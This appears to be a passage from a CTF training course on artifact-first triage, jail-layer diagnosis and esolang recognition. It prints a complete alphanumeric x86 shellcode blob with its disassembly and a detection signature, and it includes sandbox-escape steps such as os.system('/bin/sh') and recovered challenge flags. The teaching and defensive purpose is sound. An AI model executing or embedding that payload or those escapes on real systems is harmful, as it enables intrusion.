**Representational diagram.** The reason "source" is the right first move isn't that it's cheap (lots of cheap moves exist) — it's that it fully resolves the hypothesis set no matter what it returns:

```mermaid
graph TD
    H["Hypothesis set: {H1 calculator, H2 crypto, H3 jail}"]
    H -->|"free move: type 'source'"| S{"What the source actually contains"}
    S -->|"plain arithmetic, no eval()"| R1["H1 confirmed — H2, H3 eliminated"]
    S -->|"modexp / key material present"| R2["H2 confirmed — H1, H3 eliminated"]
    S -->|"eval() + alarm + hardened restrictions"| R3["H3 confirmed — H1, H2 eliminated"]
```

Every branch collapses three hypotheses down to one. That's the property worth naming.

**Abstract invariant rule.** Call the three candidates your **hypothesis set** — the small, explicit list of mechanisms still consistent with what you've observed. A **discriminating experiment** is any move — a command, a glance, a tool run — whose *worst-case* outcome still shrinks that set substantially. Its **elimination count** is just that: how many hypotheses survive, in the worst branch, after you run it. You don't compute a number with a formula — you count survivors per branch and prefer whichever experiment leaves fewer, breaking ties by cost. "Source" wins here by leaving exactly one survivor in *every* branch.

---

### First-Principles Mechanism & Misconceptions

**The causal "why."** Early in a misc challenge you don't know which of your established concepts applies, so any effort you sink into executing one of them (disassembling, frequency-analyzing, hand-crafting an escape payload) is effort spent *betting* on a hypothesis you haven't earned the right to prefer yet. An experiment is valuable in proportion to how much it narrows that bet, not in proportion to how likely it feels to pay off immediately.

**Misconception 1 — "I need to compute information gain with a formula."**

> [!question] Predict  
> To decide between "type `source`" and "immediately try one jail-escape payload blind," do you need entropy or probability arithmetic to know which is better?
>
> > [!check]- Refute → Repair  
> > No. Count survivors per branch by hand. "Type `source`": every branch leaves 1 survivor (shown above). "Try one blind escape payload": if it works, H3 is confirmed (1 survivor) — but if it fails, you've learned almost nothing, because a failure is consistent with H3 (wrong payload syntax for a real jail) *and* with H1/H2 (there was never a jail to escape). Worst-case branch: still 3 survivors. Repair: the comparison needed no math — "1 survivor in the worst branch" beats "3 survivors in the worst branch" by plain counting. Prefer `source`.

**Misconception 2 — "The best first move is the one most likely to succeed."**

Internetwache CTF 2016's **Eso Tape** makes the counter-case well. It was filed under the *Reversing* category at 80 points, with 69 teams eventually solving it, and handed out one file, `priner.tb`, containing lines built from a small repeating alphabet of symbols — #, %, +, -, & and *. The category tag "Reversing" invites the expensive move: load it in a disassembler, hunt for a stack frame and calling convention per CTF08. [ctftime](https://ctftime.org/writeup/2563)[ctftime](https://ctftime.org/writeup/2703)

> [!question] Predict  
> A novice trusts the "Reversing" tag and opens `priner.tb` in a disassembler first. What happens, and what should they have done instead?
>
> > [!check]- Refute → Repair  
> > The disassembler has nothing to chew on — `priner.tb` is plain printable text, not a compiled binary; the established `file`/`strings` triage from CTF08 would show plain ASCII in seconds, for free, before any heavier tool. More tellingly, solvers who simply *looked* at the raw text immediately recognized its shape — a small fixed symbol alphabet arranged in short repeating blocks — as esolang-like rather than binary-opcode-like or ciphertext-like, exactly the syntax-as-fingerprint recognition skill from ch00.it01. One writeup records exactly this: the odd mix of symbols plus the challenge's own name immediately suggested an esoteric language, sending the solver to esolangs.org's language list rather than to a disassembler. Repair: the category tag was a weak, even misleading, signal; the free glance at already-given content was both cheaper *and* the one that collapsed {RE, crypto, esolang} down to {esolang} — RE and crypto were never seriously supported by what the file actually looked like. "Most likely to succeed" (trust the tag, reach for the matching tool) cost real time against a hypothesis the content itself didn't support. [ctftime](https://ctftime.org/writeup/2703)

**Boundary condition.** This counting game only works while your hypothesis set stays small (2–4) and the candidates are genuinely exclusive explanations of the same artifact. If you can't state what each hypothesis predicts you'd observe, you don't have a hypothesis set yet — you have a hunch, and the next move should be building the list, not testing it.

**Time discipline.** Spend no more than 2–3 minutes on passive reconnaissance (banners, filenames, extensions, an obvious free command like `source`) before you have at least two named hypotheses. Stop-and-re-triage condition: if 10 minutes pass and you still can't name two competing mechanisms the artifact could be, you're missing an established concept, not missing an experiment — go back to CTF01/06/08 or ch00.it01 before trying another test.

---

### Contrasting Cases

| Challenge | Hypothesis set at first contact | Discriminating move | Worst-case survivors after |
| --- | --- | --- | --- |
| PyAuCalc (0CTF/TCTF 2020) | {calculator, crypto, jail} | Type `source` (free, offered) | 1 — every branch |
| Eso Tape (Internetwache 2016) | {RE binary, crypto ciphertext, esolang} | Look at the raw text's symbol/structure (free, already given) | 1 — content doesn't look binary or like ciphertext |

**Non-example.** n00bzCTF 2023's **Big Blacklist** gives you nothing to hypothesize about: on connection, the server itself prints its own source file to the screen, including the full blacklist of forbidden tokens, before you've typed anything. There is no hypothesis set to build and no experiment to choose — category and mechanism arrive for free in the same breath. This is not a smaller version of the counting game; it's a different situation entirely (a known-mechanism filter-bypass puzzle), and recognizing *that* distinction — "do I even have uncertainty worth spending an experiment on?" — is itself part of this skill. [ctftime](https://ctftime.org/writeup/37230)

---

### Exit Check (Unassisted Production)

> [!question] Mechanism recall  
> In your own words: what separates a "discriminating" experiment from a merely "cheap" one?
>
> > [!check]- Answer & Why  
> > Cheapness is about cost; discrimination is about what survives in the *worst* branch of the outcome. A cheap experiment that leaves your hypothesis set unchanged in its worst branch (like a blind escape payload that fails) isn't discriminating — it just happened to be free. Cost is the tie-breaker between two experiments that discriminate equally well, not the primary criterion.

> [!question] Discrimination  
> For Eso Tape, compare two possible next moves once you suspect "esolang": (a) immediately try writing your own interpreter from scratch by guessing symbol meanings, or (b) search esolangs.org's language list using words from the challenge's own name and file extension. Which better fits the counting heuristic, and why?
>
> > [!check]- Answer & Why  
> > (b). The real solve used exactly this: the challenge's name ("Eso **Tape**") and the file extension `.tb` pointed toward the word "tape," which led directly to the esolang **TapeBagel** on the language list, after which the archived program's output was reproduced to recover the flag `IW{ILOVETAPEBAGEL}`. That lookup is seconds of effort and, in its worst branch (no match found), costs you nothing — you haven't invested in a wrong interpreter. (a) is expensive and, in its worst branch (your guessed semantics are wrong), teaches you almost nothing about which esolang you're even facing. [ctftime](https://ctftime.org/writeup/2563)

> [!question] Novel transfer  
> grepCTF's **esoF*ck 2** (misc) hands you a file whose content is lines of the word "Ook." repeated with varying punctuation, no other label. Build a two-hypothesis set from your established concepts and name the cheapest discriminating move.
>
> > [!check]- Answer & Why  
> > Reasonable set: {H-cipher: "Ook." tokens encode a substitution cipher} vs. {H-esolang: this is literally the Ook! esoteric language, a known Brainfuck variant that uses "Ook." in place of Brainfuck's symbols}. The cheapest discriminating move is free and complete-information, same shape as the `source` command above: paste the raw text into a public Ook!/Brainfuck decoder. The real solve did exactly this — feeding the file into a Brainfuck-family interpreter produced readable output directly, which was then decoded to recover the flag`grepCTF{3sot3r1c_l4ngu4g3s_4r3_0k!}`. Either branch (valid program output vs. garbage) fully resolves which hypothesis holds, for the cost of one paste. [ctftime](https://ctftime.org/writeup/36688)

---

### Retention Anchors

- **hypothesis set** — the small, explicit, mutually-exclusive list of mechanisms still consistent with what you've observed; build it before testing it.
- **discriminating experiment** — a move chosen by its *worst-branch* effect on that set, not by how likely it feels to directly solve the challenge.
- **elimination count** — survivors remaining in the worst branch; smaller is better, cost breaks ties. No formula required — count.
- Causal edge: category tags and banner framing (e.g., "Reversing," "calculator") are *weak* evidence — treat them as one hypothesis-seeding input, never as a settled answer.
- Refuted: "information gain needs entropy math" → counting survivors per branch suffices.
- Refuted: "pick the experiment most likely to succeed" → pick the one that shrinks the hypothesis set most in its worst outcome, even if it feels less directly like "solving."

## Chapter 0 Synthesis: Substrate Refresh: Jails, Esolangs, and Framing Uncertainty

Three habits run through this chapter. **Measure before you name** (recognition cues). **Map symptom to layer before you reach for a bypass** (jail diagnosis). **Choose moves by their worst branch, not their hope** (hypothesis elimination). The practice below mixes them, as real challenges do.

### Cross-Unit Mental Model Map

```mermaid
flowchart TD
    A["Unknown challenge artifact or service"] --> B["Seed a hypothesis set (banner and category tags are weak evidence)"]
    B --> C["Choose experiment by worst-branch survivor count"]
    C --> D{"What kind of thing is it?"}
    D -->|"A file or blob of strange syntax"| E["Measure k, top-share p, delimiter balance"]
    E -->|"small k, high p, balanced"| F["Esolang-like: run it in an interpreter"]
    E -->|"p near 1/k, flat"| G["Cipher-like or encoded: try decoders"]
    E -->|"noise or XOR skew"| H["Cues fail: treat as hints, not proofs"]
    D -->|"A restricted service or shell"| I["Read the symptom"]
    I -->|"Rejected before anything runs"| J["Language layer: restricted-eval"]
    I -->|"Paths or files wrong, syscall succeeded"| K["Filesystem layer: chroot"]
    I -->|"Syscall dies or hangs on a valid call"| L["Syscall layer: seccomp"]
    J --> M["Layers can stack: re-run diagnosis after each step"]
    K --> M
    L --> M
    F --> N["Output confirms or refutes the hypothesis"]
    G --> N
    M --> N
    N --> C
```

Read the loop at the bottom: every result becomes new evidence that shrinks the hypothesis set, and the next experiment is chosen from what survives.

### Side-by-Side Discrimination Table

**Jail layers: which one is talking?**

|  | Restricted-eval (language) | `chroot` (filesystem) | `seccomp` (syscall) |
| --- | --- | --- | --- |
| **Acts when** | Parse, compile, or attribute-access time | Path resolution | Syscall entry |
| **Typical symptom** | `SyntaxError`, `NameError`, or rejection before any output | Command runs, but files or paths are missing or incomplete | `Bad system call`, kill, hang, or `EPERM` on an otherwise-valid call |
| **What it never does** | Filter a running process | Block a syscall | Look at your cwd or uid |
| **Trap** | Assuming the jail is the OS | Reading `uid=0` as "full access" | Blaming the path when the call itself is denied |
| **Both can be true?** | Yes, layers stack. Diagnose again after each step. |  |  |

**Recognition and elimination: easy confusions**

| Pair | Looks like | Actually differs by | Failure mode |
| --- | --- | --- | --- |
| Esolang vs cipher | Both are unreadable | Esolang: small $k$, high $p$, balanced delimiters. Cipher: $p \to 1/k$ | Assuming "alien syntax = cipher" (`base64 -d` gave exit 1 and six junk bytes) |
| Recognize vs learn the language | Both feel like "understanding it" | Recognition plus an interpreter is enough | Spending hours studying a language you only needed to run |
| Likely-to-solve move vs discriminating move | Both feel productive | The discriminating move is judged by survivors in its worst branch | Picking the "most likely to work" test that leaves every hypothesis alive |
| Banner or tag vs evidence | Both seem informative | Tags like "Reversing" or "calculator" only seed hypotheses | Treating a label as a settled answer |
| Cue vs proof | Both feel decisive | Malbolge-style noise defeats the small-alphabet cue, and single-byte XOR keeps skew | Declaring "it's Brainfuck" or "it's not a cipher" from statistics alone |

### Interleaved Practice Set

> [!question] Problem 1: A file and a first move  
> You get `prog.txt`, 312 characters long. It uses only `+ - < > [ ] . ,` (so $k = 8$). The most common symbol is `+` at about 38% (so $p \approx 0.38$, while $1/k = 0.125$). The brackets balance, 14 opening and 14 closing.  
> Your candidate hypotheses are: **H1** an esolang from the Brainfuck family, **H2** a flat substitution cipher, **H3** a base-encoded blob, **H4** noise-like output (Malbolge-style).  
> **(a)** Which first move is better, running `base64 -d prog.txt` or measuring $k$, $p$ and bracket balance? Justify by counting survivors in the worst branch.  
> **(b)** Having seen these numbers, what do you do next, and how sure may you be?

> [!check]- Answer & Why  
> **(a)** Measure $k$, $p$ and balance. Running `base64 -d` only tests H3. If it fails, which is the likely outcome, it eliminates one hypothesis and leaves three. If it succeeds, you've learned little about whether the output is meaningful. The measurement costs seconds and splits the set. Small $k$, high $p$ and balanced delimiters count against H2 (flat frequencies) and H3 (a base64 alphabet has 64 symbols). That leaves H1 plus the H4 caveat, so at most 2 survivors in the worst branch.  
> **(b)** Run it in a Brainfuck-family interpreter. You are not learning the language, only recognizing it and letting the interpreter produce the answer. Treat the statistics as a strong hint, not a proof. If the output is junk, go back to H4 and the cipher family rather than insisting on H1.

> [!question] Problem 2: Three symptoms, three layers  
> You are poking at three different jailed services. Name the layer for each and say what the tempting wrong conclusion would be.  
> **(a)** `__import__("os")` returns `NameError: name '__import__' is not defined`. Nothing else printed.  
> **(b)** In a shell, `id` shows `uid=0(root)`, but `cat /flag` says `No such file or directory`. `ls /` shows only six entries.  
> **(c)** `python3 -c "import socket; socket.socket().connect(('10.0.0.5', 80))"` ends with `Bad system call`.

> [!check]- Answer & Why  
> **(a)** **Language layer (restricted-eval).** The rejection happened before any process ran, so there is no process for a kernel filter to act on. The tempting wrong conclusion is that the machine itself blocks `os`. Only the interpreter's namespace is restricted.  
> **(b)** **Filesystem layer (`chroot`).** The `cat` syscall succeeded in resolving a path, and the path simply doesn't exist inside the remapped root. The tiny `ls /` supports this. The tempting wrong conclusion is that root means full access. `uid=0` says nothing about filesystem or syscall state.  
> **(c)** **Syscall layer (seccomp).** A valid call died at kernel entry. The tempting wrong conclusion is "the network path is wrong." seccomp doesn't look at paths, cwd or uid, only the syscall number and sometimes its arguments.

> [!question] Problem 3: The "calculator" banner  
> You `nc` to a service whose banner says `Category: Reversing — calculator`. Sending `1+1` returns `2`. Your hypothesis set is: **H1** a Python `eval` wrapper, **H2** a custom stack VM, **H3** an esolang-based evaluator.  
> Compare two next moves by counting worst-branch survivors:  
> **X.** Send `2*3`, `10-4` and a few more valid expressions.  
> **Y.** Send the malformed input `1+`.  
> Which would you pick, and what does a Python-style traceback tell you about which jail layer is in play?

> [!check]- Answer & Why  
> **Pick Y.** Move X sends inputs that all three hypotheses would handle identically, so worst-branch survivors stay at 3. Move Y is more informative. A Python `SyntaxError` traceback eliminates H2 and H3 at once, since a VM or esolang evaluator wouldn't produce one. A generic error message leaves H2 and H3 (2 survivors) and removes H1. Either way the worst branch has at most 2 survivors, better than 3.  
> The banner is weak evidence. It seeded the hypotheses but doesn't settle anything. If a `SyntaxError` does appear, the failure happens at parse time before execution, which matches the language-layer (restricted-eval) symptom, so you would diagnose that layer first.

> [!question] Problem 4: Stacked layers  
> You've bypassed an `eval` filter and `os.system('id')` now runs. Then:
>
> - `os.system('cat /flag')` prints `No such file or directory`.
> - `os.system('ls /')` shows a small root, but `ls /bin` shows a static `sh`.
> - `os.system('/bin/sh')` kills the process with `Bad system call`.  
>   **(a)** Which layers are active now, and is any single layer enough to explain all three results?  
>   **(b)** A teammate says, "I remember a bypass from an earlier CTF, so I'll just run that." What is the fix to this habit?

> [!check]- Answer & Why  
> **(a)** Three layers have shown up. The language layer was bypassed, since `os.system` ran. `chroot` explains the missing `/flag` and the small root, because the syscall worked but the path doesn't exist in the remapped tree. `seccomp` explains the death of `/bin/sh`: the file exists, so a path problem can't account for it, and a valid call died at the kernel. No single layer explains all three, so this is the `boj`-style case where two jail layers are true at once. Diagnose again after each step.  
> **(b)** Recognition before recall. Identify which layer you are facing from the symptom before reaching for a remembered bypass, because a bypass for one layer does nothing against another.

### Novel Transfer Challenge

> [!question] The silent submission  
> A grader service accepts a program upload, runs it, and returns its output. You receive a sample file, `hello.src`, with a banner saying only `Misc`. In a hex dump it contains only three byte values: space (`0x20`), tab (`0x09`) and newline (`0x0a`). Their shares are roughly 45%, 30% and 25%, so $k = 3$, and an even spread would be about 33% each. There are no other characters, so you can't judge delimiter balance from the text.  
> You upload it unchanged. The response is `interpreter loaded` followed by `Bad system call`, and nothing else.  
> **(a)** Build a hypothesis set for what the file is, and name one cheap experiment that shrinks it in its worst branch.  
> **(b)** Which jail layer does the response point to, and what does it *rule out*?  
> **(c)** What do you not get to conclude from the statistics alone?

> [!check]- Answer & Why  
> **(a)** Hypotheses: **H1** a whitespace-only esolang program, **H2** a text file whose visible characters were stripped or lost, **H3** a binary or cipher blob that happens to use few bytes. The cheap move is to run it locally in an interpreter for the whitespace-style esolang (or inspect it with `cat -A` or `xxd`). Because you can't see the characters, measure with a tool, not your eyes. A small $k$ of 3 and a skewed split favor H1. If a local interpreter prints sensible output, H2 and H3 drop out. If it errors, you still have 2 survivors at worst, which beats a move like trying `base64 -d`, which cannot succeed on a 3-symbol alphabet and tests almost nothing.  
> **(b)** `Bad system call` after a successful load points to the **syscall layer (seccomp)**: the interpreter started, so the language and filesystem steps were fine, and a valid call then died at the kernel. It rules out a pure parse-time rejection (language layer), since something ran. It also doesn't suggest a missing-path problem, since the process was killed rather than returning `No such file`. Since layers can stack, a `chroot` could still be present too. This output just doesn't show it.  
> **(c)** You can't prove the file is the esolang, only that it matches the small-alphabet cue. Noise-style languages and single-byte XOR defeat or mimic these cues, so treat the statistics as a strong hint, and let the interpreter's output confirm or refute it. You also can't treat the banner `Misc` as evidence about the mechanism. It only seeded the hypotheses.


# The Dimension Framework: From Category to Mechanism

## Why Misc Has No Native Substrate: Reframing Category as Mechanism

## Why Misc Has No Native Substrate: Reframing Category as Mechanism

### Advance Organizer

**Where this fits.** Chapters 0 and CTF01/06/08 gave you *named toolkits*: crypto, jails, reverse engineering (RE). Each toolkit assumes you already know which one you hold. This unit covers the case where the challenge arrives with no label that fits.

**The problem it solves.** On a scoreboard, "Misc" is where challenges land when they don't belong to a named category. Many learners conclude that Misc means "a bag of unrelated tricks, memorise as many as you can." This unit replaces that with a method: look at the artifact first, then ask which mechanism explains what you see.

**Three terms, defined now:**

| Term | Plain meaning |
| --- | --- |
| **Category-less challenge** | A challenge where no named category's signature (the "this is crypto" or "this is a jail" feeling) matches the artifact. |
| **Mechanism dimension** | One of a small, fixed set of *questions about how the artifact works*. The answer to a dimension is not a topic, it is a property of the file or service. |
| **Artifact-first triage** | Spending your first minutes on cheap observations of the file or service itself, before reading hints, searching writeups, or picking a category. |

**Refresher (ch00.it03).** You learned to treat uncertainty as a counting game: list the hypotheses still alive, and prefer the experiment that kills the most of them per second of effort. That is the engine used all unit.

**Provenance and environment (read once).**

- **Artifact:** `misc/others/jarvisoj-basic-shellcode/shellcode` in the public archive `github.com/ctf-wiki/ctf-challenges` (commit `18d67d1`). It was a JarvisOJ "basic" challenge. [Unverified] the original platform's current status and its intended solution. This unit does not depend on either, and recovers no flag.
- **Environment where every output below was observed:** Ubuntu 24.04.5 LTS container (not Kali), `file` 5.45, GNU binutils 2.42 (`objdump`), Python 3.12.3, git. On Debian/Kali the packages are `file`, `binutils`, `python3`, `git`. [Unverified] that the formatting is byte-identical on Kali.
- **Free tools only.** Nothing here needs a licence or hardware.
- **Safety rule.** You will *read* this file. You will never *run* it. Treat any unknown binary-looking blob as hostile until you know what it is, and do all handling in a throwaway VM you own.

---

> [!question] Entry Prediction  
> A file named `shellcode` sits in your folder. Before you open it, answer from what you already know: (1) What will `file shellcode` print if the name is honest? (2) If instead it prints `ASCII text`, does that tell you the name was a lie?
>
> > [!check]- Answer & Why  
> > (1) An honest raw machine-code blob usually prints `data` (no recognisable structure) or occasionally a CPU-specific guess. It does not print `ASCII text`.  
> > (2) No. `ASCII text` only says every byte is a printable character. It does not say what the characters *mean*. A name is a claim made by the challenge author, and a claim is a prior, not evidence. The rest of this unit shows how to test the claim cheaply.

---

### Intuition to Formalism (Concreteness Fading)

#### Step 1: Concrete

Here are the real contents of the file, all 618 characters:

```
PYIIIIIIIIIIIIIIII7QZjAXP0A0AkAAQ2AB2BB0BBABXP8ABuJIYIhkmKzyCDq4l4FQyBlrRWEahI1tLKT16Pnk1ftLnkPvwlnkW6fhNkan5pNkgF6XPOR8T5HsCivaN19okQSPlKRLvD6DNk3uelNkpTthRXuQ9znk2jEHLK1Ja0FaXkhcTtBink4tlKUQhnvQYotqo0ylnLMTO0SDEWZahOtMwqhG8kXteksLwTdh1e8aLKsja4uQ8kavLKdLrklK0ZeL7qjKLKUTLKuQM8k9bdvDeL1qiSnR5XVIXTOyjENikrphNnrnVnhlBrzHooKOYoyok93u7tOKCNyHzBBSnguLgTcbyxlNKOYoYoMYaUTHphRL2LupQQ0htsFRTn541x3E2Se5T26PyKK8QLTddJlIZFBvyoSeUTLIkrv0oKy8ORpMmlk7Gl6DBrm8SoyoioyoaxrOqh0XwP1xu1Qw1upBbHrmrED3T34qiKOxQLTdEZOyZCaxQmRxgPUp0hpnPn4srRe8BDSo2PT7axqOCWROpophSYpnSo04u83K72Peu70hBpCsqDpF4qHIMXpLQ429k98aEaJr1BF3Ca3bIozp01IPf0Yof5GxAA
```

You cannot read this. Your brain offers category guesses: "base64?", "some cipher?", "a password?" Those guesses are *category* thinking: each one names a topic and then hunts for a trick inside it. We will do something else: list what the file could *be*, then run the cheapest observation that kills the most possibilities.

**Terms you need first** (used in every experiment below):

- **Byte:** one unit of file storage, a number from 0 to 255. A text file is a row of bytes, each standing for a character.
- **Hex:** a way of writing a byte as two symbols from `0-9a-f`. The letter `P` is byte `0x50`.
- **Base64:** a scheme that wraps *any* bytes into text using 64 symbols (`A-Z`, `a-z`, `0-9`, `+`, `/`, and `=` as padding at the end).
- **Machine code / x86:** the numbers a CPU executes directly. "x86" is the CPU family in most PCs. Each byte or short group of bytes is an **instruction** such as "add these two registers."
- **Disassembler:** a program that reads bytes *as if* they were machine code and prints each instruction in readable form (`objdump -D` does this).
- **Shellcode:** a small piece of machine code, traditionally used to hand an attacker a command prompt.

#### Step 2: Representational

Write the hypothesis set as a table. "Alive" means nothing seen so far contradicts it.

| ID | Hypothesis about the 618 characters | What would have to be true |
| --- | --- | --- |
| H1 | It is hex text | Only `0-9a-fA-F` appear |
| H2 | It is base64 of some real file | Alphabet fits base64; decoded bytes show a recognisable structure |
| H3 | It is crypto output (CTF01 family) | Looks structureless; no recognisable wrapper |
| H4 | It is plain text (a key, a password) | Reads as words or a known format |
| H5 | It is machine code that happens to be written using only letters and digits | Read as instructions, it makes coherent, purposeful sense |

And the **five mechanism dimensions**: five questions you ask of *any* artifact. They are named here as a map, and each gets its own treatment later (the next unit takes the first two apart).

| Question | One-word handle | Asked of this file |
| --- | --- | --- |
| What *is* the thing, structurally? | representation | bytes in a file |
| How is it *wrapped* for transport or hiding? | encoding | letters-and-digits costume? |
| Does it *remember* anything between inputs? | state | it is a static file: nothing to remember |
| Does *when* it responds matter? | timing | it is a static file: no responses |
| What does it *mean* when interpreted? | semantics | data to read, or code to run? |

Two of five dimensions (state, timing) are eliminated for free: a static file does not respond over time. That is the first elimination, and it cost zero seconds.

#### Step 3: Abstract invariant

> **Rule.** For a category-less challenge, write down which mechanism dimensions the artifact could vary along, cross off the dimensions the artifact's *form* rules out, then list hypotheses only for the dimensions left. Run the experiment that kills the most hypotheses per second.

---

### First-Principles Mechanism & Misconceptions

#### Worked Example: the full triage, with the decision at every step

**Timebox for a novice: 15 minutes total.** The four experiments below take 0.045 s of machine time (measured as one `time` run), so the budget is almost entirely your reading time. **Stop and re-triage if** you pass 15 minutes, or two experiments in a row leave the alive-count unchanged.

```mermaid
flowchart TD
  A[Artifact: 618-char file named shellcode] --> D{Cross off dimensions}
  D -->|static file| X[state and timing eliminated]
  D --> H[Hypotheses H1 to H5 alive]
  H --> E1[E1 file: 0 killed]
  E1 --> E2[E2 character inventory: H1 killed]
  E2 --> E3[E3 base64 decode plus file: H2 weakened, wrong path]
  E3 --> E4[E4 read as x86 instructions]
  E4 --> S{Is there purposeful structure?}
  S -->|run of 16 identical instructions| R[H5 supported: code in a costume]
  S -->|only no-error result| N[Not evidence: random text also passes]
```

**E1. `file`, 1 second.** Triggered by: "unknown file, always start here" (CTF08).

```bash
file shellcode
# observed: shellcode: ASCII text, with very long lines (618), with no line terminators
```

- **Decision:** no recognisable signature. This kills nothing, since all five hypotheses produce text. We still run it because it is nearly free and it *confirms* we are not holding a hidden zip or image.
- **Alternative rejected:** jumping to a base64 decode "because it looks like base64." That is category-first thinking; E1 and E2 cost less than a wrong guess.

**E2. Character inventory, 10 seconds.** Triggered by: "text with an unknown wrapper: ask what characters can appear."

```bash
python3 -c "
d=open('shellcode','rb').read()
print('distinct bytes:',len(set(d)),'| all alnum:',d.isalnum(),'| contains + / = :',any(c in d for c in b'+/='))
print('chars above F (non-hex):',sorted(set(chr(c) for c in d if chr(c) not in '0123456789abcdefABCDEF'))[:6],'...')"
# observed:
# distinct bytes: 62 | all alnum: True | contains + / = : False
# chars above F (non-hex): ['G', 'H', 'I', 'J', 'K', 'L'] ...
```

- **Decision:** letters beyond `F` appear, so **H1 (hex) is dead.** Alive: H2, H3, H4, H5 (4 of 5).
- **A free fact to hold:** exactly the 62 symbols `A-Z a-z 0-9` appear, with no `+`, `/`, `=`. Base64 can still fit (a subset of its alphabet, unpadded). So E2 did not touch H2.

**E3. Base64 decode, then ask what it produced, 20 seconds.** Triggered by: "alphabet fits base64, so test it before trusting it."

```bash
python3 -c "import base64;r=base64.b64decode(open('shellcode','rb').read()+b'==',validate=True);open('/tmp/b64.bin','wb').write(r);print('decoded bytes:',len(r));print(r[:12].hex(' '))"
file /tmp/b64.bin
# observed:
# decoded bytes: 463
# 3d 82 08 20 82 08 20 82 08 20 82 08
# /tmp/b64.bin: data
```

#### The failed path: H2 (base64) looked alive and wasn't

The decode ran **with no error** and produced 463 bytes. A beginner reads "no error" as "confirmed." Look at the output instead: `82 08 20` repeats. That pattern is not data, it is an *echo*. In base64, the letter `I` stands for the 6-bit number 8. Four `I`s in a row (`IIII`) become exactly the three bytes `20 82 08`. The file has a run of 16 `I`s, so the decoder faithfully echoes that run.

**Evidence that kills H2 as "base64 of a recognisable file":** `file` reports plain `data`, and the first bytes are the input's own repetition, not a header. **What it corrects:** *"A decoder that finishes without an error has confirmed my hypothesis."* Any text made only of base64 symbols will decode without error, so success carries no information.

**Honest residue.** `data` does not kill "base64 of an encrypted blob" (H3 plus H2). It kills only the *recognisable-file* version. This is why we move to an experiment with a different shape, not a bigger decode.

**E4. Read the bytes as x86 instructions, 30 seconds.** Triggered by: the filename claims *shellcode*, E2 left four hypotheses alive, and CTF08 gave you `objdump`.

```bash
objdump -D -b binary -m i386 -M intel shellcode | sed -n '8,12p;25,28p'
# observed (offset, byte, instruction):
#    0: 50    push   eax
#    1: 59    pop    ecx
#    2: 49    dec    ecx
#    3: 49    dec    ecx
#    4: 49    dec    ecx
#   ...
#   12: 37    aaa
#   13: 51    push   ecx
#   14: 5a    pop    edx
```

Rendered across the first 45 bytes (`0x00`–`0x2c`), the same run shows `push eax; pop ecx;` then **sixteen** `dec ecx` (offsets `0x02`–`0x11`), then `aaa; push ecx; pop edx; push 0x41; pop eax; push eax; xor BYTE PTR [ecx+0x30], al; …`.

#### The trap inside E4, and the sanity check that resolves it

Over the whole file, the disassembler printed **342 instruction lines and 0 `(bad)` lines** (`(bad)` is its marker for "these bytes are not a valid instruction"). Tempting conclusion: "all bytes decode cleanly, so it is code." Do not draw it. x86 is a dense instruction set: nearly any byte string decodes. So we ran a sanity check on random letters and digits:

```bash
# 300 random 618-character strings drawn from A-Za-z0-9, same objdump settings
# observed: real file: (342 instructions, 0 bad, 17 xor-to-memory, longest identical run 16)
#           random x300: any (bad): 0 | xor-to-memory count range: 2 to 21 | longest identical run, max: 3
```

| Signal | Real file | Random letters/digits | Discriminates? |
| --- | --- | --- | --- |
| `(bad)` lines | 0 | 0 in all 300 | **No** |
| xor-to-memory count | 17 | 2 to 21 | **No** (17 sits inside the range) |
| Longest run of one identical instruction | 16 | max 3 | **Yes** |

- **Decision:** the discriminator is **purposeful shape**, not "no errors" and not the xor count. A run of 16 identical register adjustments plus an instruction that writes into memory near itself is how a *decoder stub* (a tiny front section that rewrites the rest of the file into the real payload) looks.
- **H5 is supported, H4 and H3 are weakened, but not proven dead.** [Inference] The prefix `PYIIIIIIIIIIIIIIII7QZ…` matches the opening of known alphanumeric-shellcode encoders; I did not check a specific encoder's output, so treat the family name as a lead to verify, not a fact.
- **Stopping point.** The mechanism question for this unit is answered: *the artifact is code wearing a letters-and-digits costume.* Recovering what the body does is a later unit's work and needs an isolated emulator. **Do not execute it on your host.**

**Dead-end count: 1 (base64), within the budget of 2.** H1 died for free at E2.

#### Defensive pairing: the signature a defender uses

The same observation is a detection rule. A literal prefix match flags this specific family of blobs in logs or uploads:

```bash
grep -c 'PYIIIIIIIIIIIIIIII7QZ' shellcode
# observed: 1
```

That is a signature for *this prologue only*; a different encoder or register choice will not match. [Inference] Broader detection needs the structural cues (a long run of identical instructions inside a letters-only blob), which a single fixed string cannot capture.

#### Misconception refutation (Predict → Refute → Repair)

> [!question] Misconception 1: "Misc is an arbitrary grab-bag; there is no transferable method."  
> **Predict:** Before reading further, say what you would do first with a file you have never seen. Then check whether your answer used the *file* or a *category*.
>
> > [!check]- Answer & Why  
> > **Refute:** The worked example used no Misc-specific trick. The same four moves (cross off dimensions, list hypotheses, run cheapest experiment, count survivors) came from ch00.it03 and CTF08.  
> > **Repair:** Misc has no *topic* substrate, but it has a *method* substrate. Different mechanisms vary; the triage procedure does not.

> [!question] Misconception 2: "Every Misc challenge is a known trick from a writeup I haven't read."  
> **Predict:** Suppose you had never heard of alphanumeric encoders. Would the four experiments still have reached "code in a costume"?
>
> > [!check]- Answer & Why  
> > **Refute:** Yes. E2 to E4 depended only on `file`, a character inventory, a decode, and a disassembler. None needs the name of the technique.  
> > **Repair:** Recognition from writeups saves time (it would have skipped E3), but its absence does not block you. Method is the fallback; memory is the accelerator.

---

### Contrasting Cases

Same procedure, three artifacts. The point is which *dimension* explains each, not what topic it is.

| Artifact | Surface look | Experiment that decided | Mechanism that explains it | Why a category label would have misled |
| --- | --- | --- | --- | --- |
| **A. `shellcode` (this unit)** | 618 letters/digits, named "shellcode" | E4: x86 read shows run of 16 identical instructions | Wrapped (letters-only costume) + meaning (code, not data) | "Crypto" or "base64" both decode or fit without error |
| **B. A service that echoes your input in a restricted Python session** (CTF06 pattern) | Interactive prompt, no file | Send one harmless expression, observe what is blocked | **State and meaning:** the interpreter remembers nothing across calls but its builtins are limited | "Looks like a jail" is right here but would also be claimed for A by mistake if the word "shell" were over-weighted |
| **C. A text file that is plain English (non-example)** | Readable words, a hint in the first line | E1/E2 only | **No hidden mechanism** | Treating it as a puzzle wastes the timebox |

**Non-example, stated plainly:** C is *not* a category-less challenge. A challenge is category-less only when the artifact's signature fits none of your toolkits *and* the cheap experiments have not already placed it. If E1 and E2 name the mechanism, stop and use the named toolkit.

**Why the table matters:** A and B both involve "running something," yet the deciding experiments differ. The decision comes from *what the artifact lets you observe*, not from a shared label.

---

### Exit Check (Unassisted Production)

> [!question] 1. Mechanism recall  
